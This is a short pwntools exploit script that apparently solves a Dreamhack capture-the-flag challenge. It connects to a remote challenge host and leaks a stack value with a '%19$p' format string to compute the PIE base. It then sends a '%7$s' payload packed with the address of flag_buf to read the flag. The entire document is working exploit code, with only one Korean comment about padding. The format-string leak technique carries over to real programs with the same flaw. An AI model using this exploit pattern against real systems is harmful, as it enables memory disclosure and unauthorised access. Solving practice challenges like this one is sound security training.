from pwn import *
p = remote('host3.dreamhack.games', 14427)
e = ELF('./chall')

flag_buf_offset = e.symbols['flag_buf']
main131_offset = e.symbols['main'] + 131

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'2')
p.send(b'%19$p')

pie_base = int(p.recvn(14).decode(), 16) - main131_offset
flag_buf = pie_base + flag_buf_offset
print(f'flag_buf : {hex(flag_buf)}')

pay = b'%7$sSEXY' # padding으로 8바이트 맞추기
pay += p64(flag_buf)

p.sendlineafter(b'> ', b'2')
p.send(pay)

p.interactive()